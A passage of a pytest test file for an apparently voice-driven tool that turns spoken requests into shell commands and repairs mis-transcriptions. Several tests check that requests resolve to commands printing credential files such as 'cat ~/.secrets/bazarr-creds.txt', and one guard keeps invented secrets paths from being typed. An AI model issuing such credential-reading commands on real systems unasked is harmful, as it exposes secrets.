        assert smn._pwd_repair(
            "which ~/ ", "which directory is this") == "pwd"

    def test_pwd_locate_question_passes(self, smn):
        assert smn._pwd_repair(
            "which jarvis", "which jarvis do you mean") == "which jarvis"

    def test_port_wrong_shape_canonicalized(self, smn):
        # sweep #4: 'what runs on port 22' drew an ssh tunnel from
        # history — anything that never touches LISTEN canonicalizes
        assert smn._port_repair(
            "ssh -N -L 40001:host2 user@host2 > /dev/null 2>&1 &",
            "what runs on port 22") == "lsof -nP -iTCP:22 -sTCP:LISTEN"
        assert smn._port_repair(
            "netstat -anp", "what runs on port 443") \
            == "lsof -nP -iTCP:443 -sTCP:LISTEN"

    def test_port_correct_ss_passes(self, smn):
        cmd = "ss -tlnp | grep :22"
        assert smn._port_repair(cmd, "what runs on port 22") == cmd


class TestSshConfigRepairAndBareToolGuard:
    """11-30 live receipts: 'Can you show the configured servers in
    our SSH config?' refused twice, then 'Show the sshconfig.'
    typed the hallucinated binary `sshconfig` (zsh: command not
    found). Grounded object is the FILE; output side gets an
    existence guard."""

    def test_ssh_config_questions_cat_the_file(self, smn, tmp_path,
                                               monkeypatch):
        monkeypatch.setenv("HOME", str(tmp_path))
        (tmp_path / ".ssh").mkdir()
        (tmp_path / ".ssh" / "config").write_text("Host bastion\n")
        for utt in (
                "Can you show the configured servers in our SSH config?",
                "Show the sshconfig.",
                "show the ssh config",
                "list the hosts in the ssh config"):
            assert smn.finalize("sshconfig", utt) == "cat ~/.ssh/config"

    def test_ssh_config_missing_unknown(self, smn, tmp_path,
                                         monkeypatch):
        monkeypatch.setenv("HOME", str(tmp_path))
        out = smn.finalize("cat ~/.ssh/config", "show the ssh config")
        assert out.upper().startswith("UNKNOWN")

    def test_ssh_non_config_untouched(self, smn):
        cmd = "ssh bastion"
        assert smn.finalize(cmd, "connect to the bastion over ssh") == cmd

    def test_hallucinated_bare_name_refused(self, smn):
        out = smn.finalize("zimbat9q", "run zimbat9q")
        assert out.upper().startswith("UNKNOWN")

    def test_guard_passes_real_and_repaired_names(self, smn):
        # installed, builtin, multi-word, path form, respell target
        assert smn._bare_tool_guard("date", "x") == "date"
        assert smn._bare_tool_guard("cd", "x") == "cd"
        assert smn._bare_tool_guard("echo hi", "x") == "echo hi"
        assert smn._bare_tool_guard("./smn", "x") == "./smn"
        assert smn._bare_tool_guard("k9s", "x") == "k9s"
        out = smn._bare_tool_guard("sshconfig", "x")
        assert out.upper().startswith("UNKNOWN")


class TestRound1130Battery:
    """11-30 pre-flip audit: 18-utterance live battery + sweep #8
    violations. Four coverage gaps (top/cpusort, tail, path,
    services), bracket balance, mumble generalization, witch/which
    determinism, btop corpus doctrine."""

    _RAW_TOOLS = ["k9s", "kasm", "jarvis", "a100-session",
                  "basicswap-bash"]

    @pytest.fixture()
    def tools(self, smn, monkeypatch):
        t = {smn._norm_name(n): n for n in self._RAW_TOOLS}
        monkeypatch.setattr(smn, "_tool_names", lambda: dict(t))
        return t

    # ---- cd recovery on model refusal ----
    def test_cd_recovery_repo(self, smn, tmp_path):
        (tmp_path / "Code" / "terminal-command-lane").mkdir(parents=True)
        (tmp_path / "Code" / "event-alpha").mkdir(parents=True)
        (tmp_path / "ai-training").mkdir()
        assert smn._cd_recovery(
            "enter the terminal command lane repository",
            str(tmp_path)) == "cd Code/terminal-command-lane"

    def test_cd_recovery_home_and_up(self, smn):
        assert smn._cd_recovery("go to the home directory", "/x") == "cd ~"
        assert smn._cd_recovery("go back a directory", "/x") == "cd .."

    def test_cd_recovery_declines_non_movement(self, smn):
        assert smn._cd_recovery("the weather today", "/tmp") is None
        assert smn._cd_recovery("what's in my path", "/tmp") is None

    # ---- view-clause: locate-form answer flips to the view form ----
    def test_view_clause_locate_form(self, smn, tools):
        assert smn._view_clause_repair(
            "which basicswap-bash",
            "show me the basicswap-bash script which is used to run "
            "the dex") == "less $(which basicswap-bash)"

    def test_locate_ask_not_flipped(self, smn, tools):
        cmd = "which basicswap-bash"
        assert smn._view_clause_repair(
            cmd, "which is the basicswap-bash") == cmd

    def test_view_clause_verbatim_branch_intact(self, smn, tools):
        utt = "open the basicswap-bash script that is used to run the dex"
        out = smn._view_clause_repair(utt, utt)
        assert out == "less $(which basicswap-bash)"

    # ---- version snap: generic ask, versioned answer ----
    def test_version_snap_generic(self, smn, monkeypatch):
        monkeypatch.setattr(
            smn.shutil, "which",
            lambda n: "/usr/bin/" + n if n == "python" else None)
        assert smn._version_snap_repair(
            "python3.11", "Open the Python terminal.") == "python"
        # versioned ask keeps the version
        assert smn._version_snap_repair(
            "python3.11", "open the python 3.11 terminal") == "python3.11"
        # multi-word answers out of scope
        assert smn._version_snap_repair(
            "python3.11 -q", "open the python terminal") == "python3.11 -q"
        # bare unversioned names never match the regex
        assert smn._version_snap_repair(
            "k9s", "pull up k9s") == "k9s"
        # base word must appear in the ask
        assert smn._version_snap_repair(
            "python3.11", "open the ruby terminal") == "python3.11"

    # ---- history-prefix resolve: the box's own spelling ----
    def test_history_prefix_resolve(self, smn, monkeypatch, tmp_path):
        h = tmp_path / "hist"
        h.write_text(": 1:0;brave-iceland\n: 2:0;ls -l\n"
                     ": 3:0;cat ~/.secrets/x\n")
        monkeypatch.setattr(smn, "HIST", str(h))
        monkeypatch.setattr(
            smn.shutil, "which",
            lambda n: "/usr/local/bin/" + n if n == "brave-iceland" else None)
        assert smn._history_prefix_resolve("brave") == "brave-iceland"
        assert smn._history_prefix_resolve("ls") is None  # no extension
        assert smn._history_prefix_resolve("xyz") is None

    def test_launch_snap_history_lane(self, smn, monkeypatch, tmp_path, tools):
        h = tmp_path / "hist"
        h.write_text(": 1:0;brave-iceland\n")
        monkeypatch.setattr(smn, "HIST", str(h))
        monkeypatch.setattr(
            smn.shutil, "which",
            lambda n: "/usr/local/bin/" + n if n == "brave-iceland" else None)
        # the model's generic spelling snaps to the box's spelling
        assert smn._launch_snap_repair(
            "start brave-browser", "Start Brave Browser.") == "brave-iceland"
        # resolver evidence still wins over the history lane
        assert smn._launch_snap_repair(
            "canines", "Open canines.ccl") == "k9s"

    def test_uptime_repair(self, smn):
        # the receipt: history attractor beat the fact tool
        assert smn._uptime_repair(
            "journalctl --user -u kube-node -n 30", "Show the uptime.") \
            == "uptime"
        # idempotent when the model already answered right
        assert smn._uptime_repair(
            "uptime", "What's the current uptime for this server?") \
            == "uptime"
        # no uptime word -> untouched
        assert smn._uptime_repair(
            "git status", "show the git status") == "git status"

    def test_cd_slash_canonical(self, smn):
        assert smn._cd_slash_repair("cd ~/") == "cd ~"
        assert smn._cd_slash_repair("cd ~//") == "cd ~"
        assert smn._cd_slash_repair("cd ~/Code") == "cd ~/Code"

    def test_absent_tool_guard(self, smn, tools):
        tools["a100session"] = "a100-session.sh"
        assert smn._launch_snap_repair(
            "a100-session.sh up", "pull up btop") \
            .startswith("UNKNOWN (tool not installed: btop)")
        # non-carded answers pass through untouched
        cmd2 = "htop"
        assert smn._launch_snap_repair(cmd2, "run htop") == cmd2

    def test_history_lane_defers_to_installed_answer(
            self, smn, tools, monkeypatch, tmp_path):
        h = tmp_path / "hist"
        h.write_text(": 1:0;brave-proxy\n")
        monkeypatch.setattr(smn, "HIST", str(h))
        monkeypatch.setattr(
            smn.shutil, "which",
            lambda n: "/usr/local/bin/" + n
            if n in ("brave-iceland", "brave-proxy") else None)
        # the model already named an installed tool; history
        # recency fills gaps, it never outranks a valid answer
        cmd = "brave-iceland"
        assert smn._launch_snap_repair(cmd, "PQ Brave browser.") == cmd

    # ---- clause retry: noise-prefixed imperatives ----
    def test_clause_retry_extracts_imperative(self, smn):
        assert smn._clause_retry(
            "System Controls, Start Brave Browser.") \
            == "Start Brave Browser"
        assert smn._clause_retry(
            "uh. open the notes thing, please.") == "open the notes thing"

    def test_clause_retry_declines_single(self, smn):
        assert smn._clause_retry("PQ Brave browser.") is None
        assert smn._clause_retry("open the notes script") is None
        assert smn._clause_retry("one, two, three") is None

    # ---- launch-snap: fan-noise receipts ----
    def test_launch_snap_canines(self, smn, tools):
        assert smn._launch_snap_repair(
            "canines", "Open canines.ccl") == "k9s"
        assert smn._launch_snap_repair(
            "UNKNOWN", "open canines") == "k9s"
        assert smn._launch_snap_repair(
            "kube dashboard", "Open up Kubernetes dashboard.") == "k9s"

    def test_launch_snap_already_correct(self, smn, tools):
        assert smn._launch_snap_repair(
            "k9s", "pull up kay nines") == "k9s"
        cmd = "k9s -n smn"
        assert smn._launch_snap_repair(cmd, "launch kay nines") == cmd

    def test_launch_snap_file_nouns_exempt(self, smn, tools):
        # view intent: the view-clause lane owns these
        cmd = "less $(which basicswap-bash)"
        assert smn._launch_snap_repair(
            cmd, "open the basicswap-bash script") == cmd

    def test_launch_snap_no_verb_no_tool(self, smn, tools):
        cmd = "git status"
        assert smn._launch_snap_repair(
            cmd, "show the current git status") == cmd
        assert smn._launch_snap_repair(
            cmd, "the weather outside") == cmd

    # ---- exact-ref must preserve surrounding punctuation ----
    def test_exact_ref_respell_keeps_paren(self, smn, tools):
        cmd = "cat $(which notes)"
        out = smn._exact_reference_repair(
            cmd, "show me the notes script")
        assert out == "cat $(which notes)"

    # ---- steering guard: mumble generalization ----
    def test_mumble_clear_refused(self, smn):
        out = smn._steering_guard(
            "clear",
            "I feel like we need to have time for this box.")
        assert out.upper().startswith("UNKNOWN")

    def test_mumble_cd_still_refused(self, smn):
        out = smn._steering_guard(
            "cd ~/Code/terminal-command-lane",
            "I feel like we need to have time for this box.")
        assert out.upper().startswith("UNKNOWN")

    def test_command_verb_passes(self, smn):
        cmd = "git status"
        assert smn._steering_guard(
            cmd, "I think we should run the tests now") == cmd

    def test_movement_words_still_pass(self, smn):
        cmd = "cd ~"
        assert smn._steering_guard(cmd, "I want to go home.") == cmd

    # ---- bracket balance ----
    def test_unbalanced_paren_refused(self, smn):
        out = smn._quote_balance_guard("cat $(which basicswap-bash")
        assert out.upper().startswith("UNKNOWN")

    def test_balanced_parens_pass(self, smn):
        cmd = "cat $(which basicswap-bash)"
        assert smn._quote_balance_guard(cmd) == cmd

    def test_awk_braces_pass(self, smn):
        cmd = "ip addr | grep inet | awk '{print $2}' | cut -d/ -f1"
        assert smn._quote_balance_guard(cmd) == cmd

    # ---- witch/which determinism ----
    def test_witch_kay_nines(self, smn, tools):
        assert smn._witch_which_repair(
            "a100-session", "witch kay nines") == "which k9s"

    def test_witch_chasm(self, smn, tools):
        assert smn._witch_which_repair(
            "kasm", "witch chasm") == "which kasm"

    def test_which_jarvis(self, smn, tools):
        assert smn._witch_which_repair(
            "jarvis", "which jarvis") == "which jarvis"

    def test_non_which_untouched(self, smn):
        cmd = "git status"
        assert smn._witch_which_repair(
            cmd, "show the git status") == cmd

    # ---- top-proc ----
    def test_cpu_question(self, smn):
        assert smn._top_proc_repair(
            "top", "what's using the most cpu") \
            == "ps aux --sort=-%cpu | head -n 6"

    def test_mem_question(self, smn):
        assert smn._top_proc_repair(
            "top", "what's using the most memory") \
            == "ps aux --sort=-%mem | head -n 6"

    def test_sorted_ps_passes(self, smn):
        cmd = "ps aux --sort=-%cpu | head -n 6"
        assert smn._top_proc_repair(
            cmd, "what's using the most cpu") == cmd

    # ---- tail ----
    def test_tail_of_readme(self, smn, tmp_path):
        (tmp_path / "README.md").write_text("x\n")
        assert smn._tail_repair(
            "journalctl --user -u smn -n 20",
            "show the last twenty lines of the readme",
            str(tmp_path)) == "tail -n 20 README.md"

    def test_tail_missing_file_untouched(self, smn, tmp_path):
        cmd = "journalctl -n 20"
        assert smn._tail_repair(
            cmd, "show the last twenty lines of the readme",
            str(tmp_path)) == cmd

    # ---- path query ----
    def test_whats_in_my_path(self, smn):
        assert smn._path_query_repair(
            "which *", "what's in my path") == "echo $PATH"

    def test_path_to_repo_untouched(self, smn):
        cmd = "cd Code/terminal-command-lane"
        assert smn._path_query_repair(
            cmd, "show the path to the code directory") == cmd

    # ---- services ----
    def test_running_services(self, smn):
        assert smn._services_query_repair(
            "journalctl --user -u * -n 30",
            "show the running services") \
            == "systemctl list-units --type=service --state=running"

    def test_systemctl_answer_passes(self, smn):
        cmd = "systemctl list-units --type=service --state=running"
        assert smn._services_query_repair(
            cmd, "show the running services") == cmd


class TestSecretFileResolve:
    """12-11 receipts: 'Kat the credentials for Bazaar underneath the
    hidden secrets directory.' fell back verbatim rc=2 — the card can
    never carry a .secrets path (SECRETISH), so the filename resolves
    against the LIVE directory listing, pre-model."""

    @pytest.fixture()
    def secrets_dir(self, tmp_path, monkeypatch):
        d = tmp_path / "secrets"
        d.mkdir()
        (d / "bazarr-creds.txt").write_text("x\n")
        (d / "jellyfin-demotion.key").write_text("x\n")
        (d / "router-admin.token").write_text("x\n")
        (d / "router-client.token").write_text("x\n")
        (d / "INDEX.md").write_text("x\n")
        monkeypatch.setenv("SMN_SECRETS_DIR", str(d))
        return d

    def test_kat_receipt(self, smn, secrets_dir):
        assert smn._secret_file_command(
            "Kat the credentials for Bazaar underneath the hidden "
            "secrets directory.") == "cat %s/bazarr-creds.txt" % secrets_dir

    def test_show_receipt(self, smn, secrets_dir):
        assert smn._secret_file_command(
            "Show the bizarre credentials in the secrets directory.") \
            == "cat %s/bazarr-creds.txt" % secrets_dir

    def test_plain_spelling(self, smn, secrets_dir):
        assert smn._secret_file_command(
            "cat the bazarr credentials in the secrets directory") \
            == "cat %s/bazarr-creds.txt" % secrets_dir

    def test_ambiguous_declines(self, smn, secrets_dir):
        # router-admin + router-client both match 'router' -> honest miss
        assert smn._secret_file_command(
            "show the router credentials in the secrets directory") is None

    def test_no_directory_mention_declines(self, smn, secrets_dir):
        assert smn._secret_file_command(
            "cat the bazarr credentials") is None

    def test_no_creds_noun_declines(self, smn, secrets_dir):
        assert smn._secret_file_command(
            "show the bazarr file in the secrets directory") is None

    def test_unknown_service_declines(self, smn, secrets_dir):
        assert smn._secret_file_command(
            "show the nonexistentapp credentials in the secrets "
            "directory") is None

    def test_real_dir_tilde_form(self, smn, monkeypatch):
        """The live default dir emits the ~/.secrets spelling — string
        shape only, guarded on the box actually having the file (the
        corpus's box truth)."""
        import os
        monkeypatch.delenv("SMN_SECRETS_DIR", raising=False)
        d = os.path.expanduser("~/.secrets")
        if not (os.path.isdir(d)
                and any("bazarr" in n for n in os.listdir(d))):
            pytest.skip("no real bazarr creds file on this box")
        assert smn._secret_file_command(
            "cat the bazarr credentials in the secrets directory") \
            == "cat ~/.secrets/bazarr-creds.txt"


class TestWhisperConfusionReceipts:
    """12-11 additions: kat->cat (command position), bazaar/bizarre
    -> bazarr (whisper 'corrects' the *arr service name into a real
    word)."""

    def test_kat_first_word(self, smn):
        out = smn.homophone_repair("Kat the file", CARD)
        assert out.split()[0].lower() == "cat"

    def test_bazaar_respelled(self, smn):
        out = smn.homophone_repair("bazaar creds", CARD)
        assert "bazarr" in out

    def test_bizarre_respelled(self, smn):
        out = smn.homophone_repair("the bizarre credentials", CARD)
        assert "bazarr" in out


class TestSecretsPathRepair:
    """12-11 probe receipt: 'cat the router credentials in the secrets
    directory' answered 'cat <cwd>/secrets/router_credentials.txt' —
    the model INVENTS the filename. Snap to the one real file, or
    degrade to UNKNOWN — an invented secrets path must never type."""

    @pytest.fixture()
    def secrets_dir(self, tmp_path, monkeypatch):
        d = tmp_path / "secrets"
        d.mkdir()
        (d / "bazarr-creds.txt").write_text("x\n")
        (d / "router-admin.token").write_text("x\n")
        (d / "router-client.token").write_text("x\n")
        monkeypatch.setenv("SMN_SECRETS_DIR", str(d))
        return d

    def test_invented_path_ambiguous_unknown(self, smn, secrets_dir,
                                             tmp_path):
        invented = str(tmp_path / "secrets" / "router_credentials.txt")
        out = smn._secrets_path_repair(
            "cat " + invented,
            "cat the router credentials in the secrets directory")
        assert out.upper().startswith("UNKNOWN")

    def test_invented_path_snaps_to_unique_file(self, smn, secrets_dir):
        out = smn._secrets_path_repair(
            "cat ~/.secrets/bazarr_credentials.txt",
            "show the bazarr credentials in the secrets directory")
        assert out == "cat %s/bazarr-creds.txt" % secrets_dir

    def test_real_path_untouched(self, smn, secrets_dir):
        real = "cat %s/bazarr-creds.txt" % secrets_dir
        assert smn._secrets_path_repair(
            real, "show the bazarr credentials in the secrets directory") \
            == real

    def test_non_secrets_cat_untouched(self, smn, secrets_dir, tmp_path):
        p = tmp_path / "notes.txt"
        p.write_text("x\n")
        assert smn._secrets_path_repair(
            "cat " + str(p), "cat the notes file") == "cat " + str(p)


class TestDiskFreeFlip:
    """12-11 battery flake receipt (2 of 3 samples): 'how much disk
    space is free' answered 'free -h' — the mem/disk confusion in the
    other direction, deterministic now."""

    def test_disk_question_free_flips_to_df(self, smn):
        assert smn._mem_repair(
            "free -h", "how much disk space is free") == "df -h"

    def test_disk_question_bare_free_flips(self, smn):
        assert smn._mem_repair("free", "how much disk space is free") == "df -h"

    def test_space_only_flips(self, smn):
        assert smn._mem_repair("free -h", "how much space is free") == "df -h"

    def test_mem_question_free_untouched(self, smn):
        assert smn._mem_repair(
            "free -h", "how much memory is free") == "free -h"

    def test_disk_df_untouched(self, smn):
        assert smn._mem_repair(
            "df -h", "how much disk space is free") == "df -h"


class TestSweep1211Round:
    """12-11 sweep tail: htop resolve (PATH_APPS), run-verb + file-noun
    launch recovery, truncated-prefix verbatim echo."""

    def test_resolve_htop_path_app(self, smn):
        # 12-11 receipt: 'can you pull up htop' drew k9s — htop is a
        # real executable with no digit/hyphen; PATH_APPS carries it
        import shutil as _sh
        if not _sh.which("htop"):
            pytest.skip("htop not installed")
        assert smn._resolve_tool_from_utterance(
            "pull up htop", {}) == "htop"

    def test_launch_snap_run_verb_file_noun(self, smn):
        # 'invoke the X script' is RUN intent — the file-noun
        # exemption is for view verbs; the snap recovers the refusal
        tools = {"jarvis": "jarvis"}
        assert smn._launch_snap_repair(
            "UNKNOWN", "invoke the jarv is script", tools) == "jarvis"

    def test_launch_snap_view_verb_file_noun_excluded(self, smn):
        tools = {"jarvis": "jarvis"}
        assert smn._launch_snap_repair(
            "less $(which jarvis)", "open the jarvis script", tools) \
            == "less $(which jarvis)"

    def test_launch_snap_relative_clause_excluded(self, smn):
        tools = {"jarvis": "jarvis"}
        cmd = "less $(which jarvis)"
        assert smn._launch_snap_repair(
            cmd, "open the jarvis script that is used to open hermes "
                 "desktop", tools) == cmd

    def test_verbatim_prefix_truncated_echo(self, smn):
        assert smn._verbatim_guard(
            "show me the basicswap-bash script",
            "show me the basicswap-bash script which is used to run "
            "the dex").startswith("UNKNOWN")

    def test_verbatim_short_prefix_passes(self, smn):
        assert smn._verbatim_guard(
            "git status", "git status please") == "git status"

    def test_respell_arg_strip(self, smn):
        # 'k9s dashboard' — 'dashboard' is part of the SPOKEN name
        # ('kubernetes dashboard'), never a subcommand
        tools = {"k9s": "k9s"}
        assert smn._launch_snap_repair(
            "k9s dashboard", "Open up Kubernetes dashboard.", tools) \
            == "k9s"

    def test_a_one_hundred_respell(self, smn):
        tools = {"a100": "a100"}
        assert smn._launch_snap_repair(
            "UNKNOWN", "run the a one hundred script", tools) == "a100"
